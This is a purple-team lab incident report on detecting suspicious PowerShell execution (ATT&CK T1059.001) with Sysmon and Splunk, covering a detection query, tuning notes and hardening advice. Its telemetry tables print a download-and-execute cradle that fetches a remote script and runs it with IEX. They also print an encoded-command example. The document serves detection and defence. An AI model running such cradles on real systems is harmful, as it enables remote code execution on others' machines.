# Incident Report — MITRE ATT&CK T1059.001 (Suspicious PowerShell Execution)

| Field | Value |
| :--- | :--- |
| **Incident ID** | `INC-LAB-20261211-T1059` |
| **Technique** | `T1059.001` — Command and Scripting Interpreter: PowerShell |
| **Tactic** | Execution (`TA0002`) |
| **Severity / Priority** | **HIGH** (P2 — Immediate Triage) |
| **Detection Rule** | [T1059.001_powershell_execution.spl](../detections/T1059.001_powershell_execution.spl) / Saved Search `T1059.001 - Suspicious PowerShell Execution` |
| **Telemetry Source** | `index=sysmon` — Sysmon Event ID `1` (`ProcessCreate`, `XmlWinEventLog:Microsoft-Windows-Sysmon/Operational`) |
| **Target Host** | `win10-target` (`192.168.56.101`, Windows 10 Pro x64) |
| **Affected Account** | `WIN10-TARGET\ikaris88` (LogonId `0x340ae`, `IntegrityLevel=High`, `TerminalSessionId=1`) |
| **Detection Status** | **True Positive (Controlled Purple Team Simulation)** |

---

## 1. Executive Summary

At `2026-12-10 22:24:30 UTC` (`2026-12-11 05:24:30 +0700`) and `2026-12-10 22:24:42 UTC` (`2026-12-11 05:24:42 +0700`), Splunk Enterprise (`192.168.56.102`) ingested Sysmon Event ID `1` telemetry from `win10-target` matching `T1059.001` suspicious PowerShell execution patterns. Two distinct execution behaviors were observed under `WIN10-TARGET\ikaris88`:
1. **Remote Download-and-Execute Cradle (`IEX`)**: `cmd.exe` spawned `powershell.exe -exec bypass -noprofile` using `MsXml2.ServerXmlHttp` to fetch `test.ps1` over HTTPS and execute it in memory via `IEX`.
2. **Base64 Encoded Payload Execution (`-EncodedCommand`)**: `powershell.exe` spawned a child `powershell.exe` with `-NoProfile -NonInteractive -EncodedCommand` carrying a UTF-16LE Base64 command (`Write-Output "Atomic-T1059.001-Sim"`).

---

## 2. Verified Telemetry & Forensic Timeline

| Timestamp (UTC) | Timestamp (+0700) | EventRecordID | ProcessId / GUID | Image | ParentImage (PID) | CommandLine | Hashes (SHA256) |
| :--- | :--- | :---: | :--- | :--- | :--- | :--- | :--- |
| `2026-12-10 22:24:30.328` | `2026-12-11 05:24:30` | `1634` | `2180` / `{3dd38326-269e-6b1b-d403-000000000300}` | `C:\Windows\System32\cmd.exe` | `powershell.exe` (`2668`) | `"cmd.exe" /c powershell.exe -exec bypass -noprofile "$comMsXml=New-Object -ComObject MsXml2.ServerXmlHttp;$comMsXml.Open('GET','https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1059.001/src/test.ps1',$False);$comMsXml.Send();IEX $comMsXml.ResponseText"` | `265B69033CEA7A9F8214A34CD9B17912909AF46C7A47395DD7BB893A24507E59` |
| `2026-12-10 22:24:30.475` | `2026-12-11 05:24:30` | `1635` | `2472` / `{3dd38326-269e-6b1b-d603-000000000300}` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `cmd.exe` (`2180`) | `powershell.exe -exec bypass -noprofile "$comMsXml=New-Object -ComObject MsXml2.ServerXmlHttp;$comMsXml.Open('GET','https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1059.001/src/test.ps1',$False);$comMsXml.Send();IEX $comMsXml.ResponseText"` | `64DD55E1C2373DEED25C2776F553C632E58C45E56A0E4639DFD54EE97EAB9C19` |
| `2026-12-10 22:24:42.177` | `2026-12-11 05:24:42` | `1656` | `6064` / `{3dd38326-26aa-6b1b-d703-000000000300}` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `powershell.exe` (`2668`) | `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAEEAdABvAG0AaQBjAC0AVAAxADAANQA5AC4AMAAwADEALQBTAGkAbQAiAA==` | `64DD55E1C2373DEED25C2776F553C632E58C45E56A0E4639DFD54EE97EAB9C19` |

---

## 3. Splunk Detection Rule & Live Output

**SPL Query (`detections/T1059.001_powershell_execution.spl`):**
```spl
index=sysmon EventCode=1 (CommandLine="*-EncodedCommand*" OR CommandLine="*-enc *" OR CommandLine="*IEX*" OR CommandLine="*Invoke-Expression*" OR CommandLine="*DownloadString*" OR CommandLine="*-NoProfile*-NonI*")
| stats count by Computer, User, CommandLine, ParentImage
| where count > 0
| eval risk="HIGH", technique="T1059.001"
```

**Verified Splunk Query Result (`18` total rows returned; key simulation hits & observed false positives below):**

![T1059.001 Splunk Detection](../screenshots/T1059.001_detection.png)

| Computer | User | ParentImage | CommandLine (Summary) | count | risk | technique |
| :--- | :--- | :--- | :--- | :---: | :---: | :--- |
| `win10-target` | `WIN10-TARGET\ikaris88` | `C:\Windows\System32\cmd.exe` | `powershell.exe -exec bypass -noprofile "$comMsXml=...;IEX $comMsXml.ResponseText"` | `1` | `HIGH` | `T1059.001` |
| `win10-target` | `WIN10-TARGET\ikaris88` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `"cmd.exe" /c powershell.exe -exec bypass ... IEX $comMsXml.ResponseText"` | `1` | `HIGH` | `T1059.001` |
| `win10-target` | `WIN10-TARGET\ikaris88` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -NonInteractive -EncodedCommand VwByAGkAdABlAC0...` | `1` | `HIGH` | `T1059.001` |
| `win10-target` | `NT AUTHORITY\SYSTEM` | `C:\Windows\System32\services.exe` | `C:\Windows\system32\msiexec.exe /V` *(Benign FP — `*IEX*` matched `msiexec`)* | `1` | `HIGH` | `T1059.001` |
| `win10-target` | `WIN10-TARGET\ikaris88` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `"...msiexec.exe" /i "...splunkforwarder-x64.msi" ...` *(Benign FP — `*IEX*` matched `msiexec`)* | `1` | `HIGH` | `T1059.001` |

---

## 4. False-Positive & Detection Tuning Notes

1. **Substring Collision on `*IEX*` (`MsiExec.exe`)**: Because Splunk search wildcards are case-insensitive, `CommandLine="*IEX*"` matched `msiexec.exe` (`ms`**`iex`**`ec.exe`), producing 4 benign installer false positives (`MsiExec.exe -Embedding ...`, `msiexec.exe /V`, and the Splunk Universal Forwarder MSI install).
   - **Recommended Tuning**: Scope the rule explicitly to PowerShell binaries (`Image="*\\powershell.exe" OR Image="*\\pwsh.exe"`) or constrain the keyword match (`CommandLine="* iex *" OR CommandLine="*;iex *"`).
2. **Administrative Automation (`VBoxService.exe`)**: Several `-EncodedCommand` rows originated from `ParentImage="C:\Windows\System32\VBoxService.exe"` under `WIN10-TARGET\Administrator` during lab orchestration. In production, exclude signed IT management orchestration parents only after verifying script block logging (`EventCode=4104`).

---

## 5. Containment, Eradication & Hardening

- **Containment**: Review `LogonId=0x340ae` session activity, terminate unauthorized `powershell.exe` child processes, and block outbound fetches to unapproved raw script hosting endpoints (`raw.githubusercontent.com` if unauthorized).
- **Hardening**:
  - Enable **PowerShell Script Block Logging** (Event ID `4104`) and **Module Logging** (`4103`) via GPO to capture decoded payload contents.
  - Enforce **Constrained Language Mode** via AppLocker / Windows Defender Application Control (WDAC) for non-administrative users.
  - Ensure **AMSI (Antimalware Scan Interface)** remains active and monitored for bypass attempts.
